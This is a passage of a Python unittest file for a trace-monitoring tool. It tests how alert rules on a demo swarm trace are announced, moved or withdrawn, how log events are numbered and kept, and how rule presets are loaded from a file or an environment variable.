        dated = dict(base, order_clock=False, alarms={})
        live._diff_alerts(dated, [rule(True, 7200.0, "t2")], [rule(True, 3600.0, "t1")], False)
        live._diff_alerts(dated, [rule(True, 7200.0, "t2")], [], False)
        self.assertEqual([e["type"] for e in live.LIVE["events"]], ["alert_revised", "alert"])
        self.assertTrue(all("order_clock" not in e for e in live.LIVE["events"]))

    # ---------------------------------------------------------------- alert-alarm-1
    def test_alerts_that_move_or_no_longer_hold_are_logged(self):
        rule = lambda rid, fired, t=None, time=None, record=None, enabled=True, **kw: dict(
            {"id": rid, "name": "Rule " + rid, "severity": "alert", "enabled": enabled, "fired": fired, "t": t, "time": time,
             "record": record, "actors": [], "why": "why " + rid}, **kw)
        before = [rule("hour", True, 3600.0, "t1"), rule("gone", True, 50.0, "t0", "R1"), rule("same", True, 100.0, "ta", "R2"),
                  rule("rec", True, 100.0, "ta", "R3"), rule("off", True, 10.0, "tx", "R4")]
        now = [rule("hour", True, 7200.0, "t2"),                       # an hourly rule on another hour
               rule("gone", False),                                   # no longer fires
               rule("same", True, 160.0, "tb", "R2"),                 # the same record, a new estimate of its time
               rule("rec", True, 100.0, "ta", "R9"),                  # another record
               rule("off", False, enabled=False),                     # switched off: nothing is said
               rule("new", True, 5.0, "tn", "R5")]
        live._diff_alerts({"records": 20, "alarms": {}}, now, before, False)
        self.assertEqual([(e["type"], e["text"]) for e in live.LIVE["events"]],
                         [("alert_revised", "Alert moved: Rule hour"), ("alert_revised", "Alert withdrawn: Rule gone"),
                          ("alert_revised", "Alert moved: Rule rec"), ("alert", "Rule new")])
        moved, gone = live.LIVE["events"][0], live.LIVE["events"][1]
        self.assertEqual((moved["was"], moved["time"], moved["severity"], moved["rule"], moved["as_of_records"]), ("t1", "t2", "info", "hour", 20))
        self.assertEqual((gone["was"], gone["why"]), ("t0", live.ALERT_REVISED))
        self.assertNotIn("time", gone)
        # a first load announces and never revises
        live.LIVE.update({"events": [], "seq": 0})
        live._diff_alerts({"records": 20, "alarms": {}}, now, before, True)
        self.assertEqual({e["type"] for e in live.LIVE["events"]}, {"alert"})
        # the rooms of the log count a revision with the alarm lines, not with the lines the log always had
        self.assertEqual(live._room({"type": "alert_revised"}), "alarm")

    def test_an_alert_built_on_an_alarm_carries_its_caveats_and_is_revised_with_it(self):
        # the demo swarm (estimated times) at 252, 432 and 828 records: a rule on the volume alarm is announced with
        # the alarm's caveat, moves with it and is withdrawn with it; so is the default volume-baseline rule
        rules = json.loads(json.dumps(live.DEFAULT_RULES)) + [
            {"id": "vol", "name": "My volume alarm rule", "severity": "alert", "conditions": [{"type": "alarm", "ids": ["volume_6h"]}]},
            {"id": "vol12", "name": "On the variant", "severity": "watch", "conditions": [{"type": "alarm", "ids": ["volume_12h"]}]},
            # a rule that needs the volume alarm and fires on a later condition (a-new-4)
            {"id": "vol-and-group", "name": "Volume alarm and a group of 10", "severity": "alert", "match": "all",
             "conditions": [{"type": "alarm", "ids": ["volume_6h"]}, {"type": "sign", "families": ["joint"], "kinds": ["group"]},
                            {"type": "group_size", "size": 10}]}]
        live.save_rules(rules)
        with open(DEMO, encoding="utf-8") as f:
            lines = f.read().splitlines()
        p = os.path.join(self.d, "demo_swarm.jsonl")
        open(p, "w").close()
        self._watch(p)
        done = 0
        for n in (252, 432, 828):
            with open(p, "a", encoding="utf-8") as f:
                f.write("\n".join(lines[done:n]) + "\n")
            done = n
            self.assertTrue(live.check(self.state))
            if n == 252:
                at252 = {r["id"]: r for r in live.evaluate_rules(self.state["session"])["rules"]}
        alerts = {e["rule"]: e for e in self._of("alert")}
        self.assertEqual(len(self._of("alert")), len(alerts))          # each rule is announced once
        self.assertTrue(alerts["vol"]["why"].endswith(live.ESTIMATED))
        self.assertIn("can still move or be withdrawn", alerts["vol"]["why"])
        self.assertTrue(alerts["vol12"]["why"].endswith(live.ESTIMATED))     # a variant's caveat too
        self.assertNotIn("can still move", alerts["watch-harm"]["why"])     # a sign rule's sentence is as it was
        # ... and the same is said in a key of its own: an alert built on signs can move too (the default
        # volume-baseline rule does, below)
        for rid in ("watch-harm", "alert-coord2", "baseline-volume"):
            self.assertEqual(alerts[rid]["can_move"], live.ALERT_CAN_MOVE, rid)
        self.assertNotIn("can_move", alerts["vol"])                    # its why says it already
        self.assertNotIn("can_move", alerts["vol12"])
        # the rule that needs the volume alarm but fired on the group: the row names the alarm, the alert its caveat
        row = at252["vol-and-group"]
        self.assertTrue(row["fired"])
        self.assertNotIn("alarm", row)                                 # it did not fire on the alarm condition
        self.assertEqual(row["alarms"], ["volume_6h"])
        self.assertEqual([c["type"] for c in row["conditions"]], ["alarm", "sign", "group_size"])
        self.assertEqual(at252["vol"]["alarm"], "volume_6h")
        self.assertEqual(at252["vol"]["alarms"], ["volume_6h"])
        self.assertNotIn("alarms", at252["watch-harm"])
        both = alerts["vol-and-group"]
        self.assertIn("linked 10 actors into one group", both["why"])
        self.assertNotIn("can still move", both["why"])                # the sentence it had is as it was
        self.assertEqual(both["can_move"], live.ALERT_CAN_MOVE + " This alert also rests on Volume alarm (3 sd, 6 h history)."
                         + live.ESTIMATED)
        self.assertEqual([(e["text"], e["as_of_records"]) for e in self._of("alert_revised") if e["rule"] == "vol-and-group"],
                         [("Alert moved: Volume alarm and a group of 10", 432), ("Alert withdrawn: Volume alarm and a group of 10", 828)])
        self.assertTrue(all("order_clock" not in e for e in self._of("sign", "alert", "alert_revised")))   # a trace with times
        rev = [(e["text"], e["rule"], e["as_of_records"]) for e in self._of("alert_revised") if e["rule"] in ("vol", "baseline-volume")]
        self.assertEqual(rev, [("Alert moved: Volume baseline: ordinary volume alarm", "baseline-volume", 432),
                               ("Alert moved: My volume alarm rule", "vol", 432),
                               ("Alert withdrawn: Volume baseline: ordinary volume alarm", "baseline-volume", 828),
                               ("Alert withdrawn: My volume alarm rule", "vol", 828)])
        self.assertFalse(next(r for r in live.evaluate_rules(self.state["session"])["rules"] if r["id"] == "vol")["fired"])

    # ---------------------------------------------------------------- reg-2
    def test_newer_kinds_of_line_do_not_push_out_the_lines_the_log_always_had(self):
        # a long run: signs and alerts early, then far more behaviour and alarm lines than the reply holds
        for i in range(14):
            live._log("sign", f"sign {i}", severity="info")
        for i in range(3):
            live._log("alert", f"alert {i}", severity="alert")
        for i in range(150):
            live._log("records", f"{i} new records")
            for _ in range(3):
                live._log("behaviour", "Behaviour change (heuristic): x", severity="info")
            live._log("alarm_revised", "Main alarm moved: x", severity="info")
        live._log("alarm", "Main alarm: y", severity="watch")
        old_types = [e for e in live.LIVE["events"] if e["type"] not in ("behaviour", "alarm", "alarm_revised", "alert_revised")]
        self.assertEqual(len(old_types), 167)
        got = live.live_status(self.state, {"since": "0"})["events"]
        # what the code before these kinds existed returned: the newest 300 of the old types (here all of them)
        self.assertEqual([e for e in got if live._room(e) == "old"], old_types[-300:])
        self.assertEqual(sum(1 for e in got if e["type"] == "sign"), 14)
        self.assertEqual(sum(1 for e in got if e["type"] == "alert"), 3)
        self.assertEqual(sum(1 for e in got if e["type"] == "behaviour"), 100)        # the newest 100, in their own room
        self.assertEqual(sum(1 for e in got if live._room(e) == "alarm"), 100)
        self.assertEqual(got[-1]["type"], "alarm")
        self.assertEqual([e["seq"] for e in got], sorted(e["seq"] for e in got))     # still in the order they happened
        newest = [e["seq"] for e in live.LIVE["events"] if e["type"] == "behaviour"][-100:]
        self.assertEqual([e["seq"] for e in got if e["type"] == "behaviour"], newest)
        # the log itself: the old types keep the 2,000 they always had, whatever else is logged
        live.LIVE.update({"events": [], "seq": 0})
        for i in range(2100):
            live._log("records", "r")
            live._log("behaviour", "b")
        kept = live.LIVE["events"]
        self.assertEqual(sum(1 for e in kept if e["type"] == "records"), live.MAX_EVENTS)
        self.assertEqual(sum(1 for e in kept if e["type"] == "behaviour"), live.LOG_ROOMS["behaviour"])
        self.assertEqual(kept[-1]["seq"], 4200)
        # with more than 300 old lines the reply holds the newest 300 of them, as before
        got = live.live_status(self.state, {})["events"]
        self.assertEqual([e["seq"] for e in got if e["type"] == "records"], [e["seq"] for e in kept if e["type"] == "records"][-300:])


class SequenceTests(unittest.TestCase):
    """The event numbers: one sequence for every kind of line, because one number (since=SEQ) is the whole cursor of
    /api/x/live_status. Main-alarm and behaviour lines are numbered in it, between the lines the log always had."""

    def setUp(self):
        live.LIVE.update({"events": [], "seq": 0})
        self.state = {"session": Session(), "busy": False, "error": None, "lock": threading.Lock()}

    def test_since_returns_every_line_once_whatever_its_kind(self):
        kinds = ["load", "sign", "alarm", "alert", "behaviour", "records", "alarm_revised", "behaviour", "alert_revised", "sign"]
        seen, since = [], 0
        for i, k in enumerate(kinds):
            live._log(k, f"line {i}")
            if i % 3 == 2 or i == len(kinds) - 1:         # a poll after every third line, as the page polls
                st = live.live_status(self.state, {"since": str(since)})
                seen += [(e["seq"], e["type"]) for e in st["events"]]
                since = st["seq"]
        self.assertEqual(seen, [(i + 1, k) for i, k in enumerate(kinds)])        # each once, in the order logged
        self.assertEqual(live.live_status(self.state, {"since": str(since)})["events"], [])


class LiveDrawerTextTests(unittest.TestCase):
    """What the Live drawer writes for the keys the feed gained (the page itself is driven by tools/interact)."""

    def setUp(self):
        with open(os.path.join(PKG, "app", "views", "live.js"), encoding="utf-8") as f:
            self.js = f.read()

    def test_a_position_in_the_file_is_not_shown_as_a_time(self):
        row = self.js[self.js.index("function feedRow(ev)"):self.js.index("function drawFeed()")]
        # the line marked by the server (order_clock on sign, alert and revised lines) says what its time is
        self.assertIn("const clocked = !!ev.order_clock;", row)
        self.assertIn("clocked ? ` · at file position ${esc(when(toTime(ev.time)))} (not a time)` : ` · in the data at ${esc(when(toTime(ev.time)))}`", row)
        self.assertIn("it was announced for file position ${esc(when(toTime(ev.was)))} (not a time)", row)
        self.assertEqual(row.count("in the data at"), 1)              # and nowhere else as a time
        self.assertIn("of the dated harmful actions loaded so far are later", row)      # a trace with times: as it was
        rules = self.js[self.js.index("function drawRules()"):self.js.index("function condWord(c)")]
        self.assertIn('${orderClock() ? "fires at file position" : "fires at"} <b>${esc(when(toTime(e.time)))}</b>${orderClock() ? " (not a time)" : ""}', rules)
        self.assertIn("an hour here is 60 records in file order", rules)

    def test_an_alert_shows_that_it_can_move(self):
        row = self.js[self.js.index("function feedRow(ev)"):self.js.index("function drawFeed()")]
        self.assertIn('ev.type === "alert" && ev.can_move ?', row)
        self.assertIn("${esc(ev.can_move)}", row)
        self.assertIn('if (ev.type === "alert" && !ev.initial && !quiet)', self.js)     # what raises a toast is unchanged


class RulesFileAndPresetTests(unittest.TestCase):
    """A rules file a hand edit broke, and the default rule set while the variable names another."""

    def setUp(self):
        self.d = tempfile.mkdtemp()
        os.environ["SWARM_TRACER_RULES"] = os.path.join(self.d, "rules.json")
        self.env = os.environ.pop(live.PRESET_ENV, None)
        self.state = {"session": Session()}

    def tearDown(self):
        os.environ.pop("SWARM_TRACER_RULES", None)
        os.environ.pop(live.PRESET_ENV, None)
        if self.env is not None:
            os.environ[live.PRESET_ENV] = self.env
        shutil.rmtree(self.d, ignore_errors=True)

    def _write(self, rules):
        with open(os.environ["SWARM_TRACER_RULES"], "w", encoding="utf-8") as f:
            json.dump({"version": 1, "rules": rules}, f)

    # ---------------------------------------------------------------- rules-preset-type-1
    def test_a_preset_that_is_no_text_does_not_break_the_rules_file(self):
        rule = {"id": "quiet-secrets-search", "name": "x", "severity": "watch",
                "conditions": [{"type": "alarm", "ids": ["first_intent"]}]}
        for bad in (["quiet"], {"a": 1}, 7):
            self._write([dict(rule, preset=bad)])
            rules, saved = live.load_rules()                           # raised TypeError for a list or an object
            self.assertTrue(saved)
            self.assertEqual([r["id"] for r in rules], ["quiet-secrets-search"])
            self.assertNotIn("preset", rules[0])
            self.assertEqual(live.rules_get(self.state, {})["in_force"], "saved")
        # a condition type that is no text: the file is no list of rules, and the defaults are used as for any such file
        self._write([dict(rule, conditions=[{"type": ["sign"]}])])
        rules, saved = live.load_rules()
        self.assertEqual(([r["id"] for r in rules], saved), (["watch-harm", "alert-coord2", "baseline-volume"], False))
        with self.assertRaisesRegex(ValueError, "condition type must be one of"):
            live.clean_rule({"name": "x", "conditions": [{"type": {"a": 1}}]})
        # a POST with such a preset saves the rule without the label (it answered 500)
        os.remove(os.environ["SWARM_TRACER_RULES"])
        out = live.rules_post(self.state, {}, json.dumps({"rules": [dict(rule, preset=["quiet"])]}).encode())
        self.assertTrue(out["saved"])
        self.assertNotIn("preset", out["rules"][0])
        # the shipped label is still kept on a shipped rule
        self.assertEqual(live.clean_rule(dict(live.QUIET_RULES[0]))["preset"], "quiet")

    # ---------------------------------------------------------------- preset-env-1
    def test_the_default_set_can_be_chosen_while_the_variable_names_the_quiet_set(self):
        default_ids, quiet_ids = [r["id"] for r in live.DEFAULT_RULES], [r["id"] for r in live.QUIET_RULES]
        got = live.rules_get(self.state, {})
        self.assertEqual((got["in_force"], got["saved"]), ("default", False))
        os.environ[live.PRESET_ENV] = "quiet"
        got = live.rules_get(self.state, {})
        self.assertEqual((got["in_force"], got["saved"], [r["id"] for r in got["rules"]]), ("quiet", False, quiet_ids))
        # asking for the default set by name gives it (it gave the quiet rules back)
        out = live.rules_post(self.state, {}, b'{"preset": "default"}')
        self.assertEqual(([r["id"] for r in out["rules"]], out["in_force"], out["saved"]), (default_ids, "saved", True))
        self.assertEqual(out["rules"], live.DEFAULT_RULES)             # the shipped rules, their default mark included
        self.assertEqual(live.load_rules()[0], live.DEFAULT_RULES)
        # {reset: true} still means "delete the saved file": the variable then names the set again
        back = live.rules_post(self.state, {}, b'{"reset": true}')
        self.assertEqual((back["in_force"], back["saved"], [r["id"] for r in back["rules"]]), ("quiet", False, quiet_ids))
        # without the variable "default" removes the file, as it always did
        os.environ.pop(live.PRESET_ENV)
        live.rules_post(self.state, {}, b'{"preset": "quiet"}')
        out = live.rules_post(self.state, {}, b'{"preset": "default"}')
        self.assertEqual((out["in_force"], out["saved"]), ("default", False))
        self.assertFalse(os.path.exists(os.environ["SWARM_TRACER_RULES"]))

    def test_the_app_asks_for_the_default_set_by_name_and_says_which_set_is_in_force(self):
        app = os.path.join(PKG, "app", "views", "live.js")
        with open(app, encoding="utf-8") as f:
            js = f.read()
        self.assertIn("R.in_force", js)
        self.assertIn("named by SWARM_TRACER_RULES_PRESET (nothing saved yet)", js)
        reset = js[js.index('$("lvReset")'):js.index('$("lvQuiet")')]
        self.assertIn('preset: "default"', reset)
        self.assertNotIn("reset: true })", reset)
        self.assertIn('alert_revised: "↻"', js)

    # ---------------------------------------------------------------- env-strict-1
    def test_the_preset_name_is_read_without_regard_to_case_or_spaces(self):
        import contextlib
        import io
        quiet_ids = [r["id"] for r in live.QUIET_RULES]
        for name in ("quiet", "Quiet ", " QUIET"):
            os.environ[live.PRESET_ENV] = name
            self.assertEqual([r["id"] for r in live.load_rules()[0]], quiet_ids, name)
        live._PRESET_WARNED.clear()
        err = io.StringIO()
        os.environ[live.PRESET_ENV] = "quite"
        with contextlib.redirect_stderr(err):
            self.assertEqual([r["id"] for r in live.load_rules()[0]], [r["id"] for r in live.DEFAULT_RULES])
            live.load_rules()                                          # said once, not at every load
        self.assertEqual(err.getvalue().count("names no shipped rule set"), 1)
        self.assertIn("'quite'", err.getvalue())
        os.environ[live.PRESET_ENV] = ""
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            self.assertEqual(live.env_preset(), "default")
        self.assertEqual(err.getvalue(), "")


def baselines_details(s):
    from agenttrace import baselines
    return baselines.details(s)


if __name__ == "__main__":
    unittest.main()
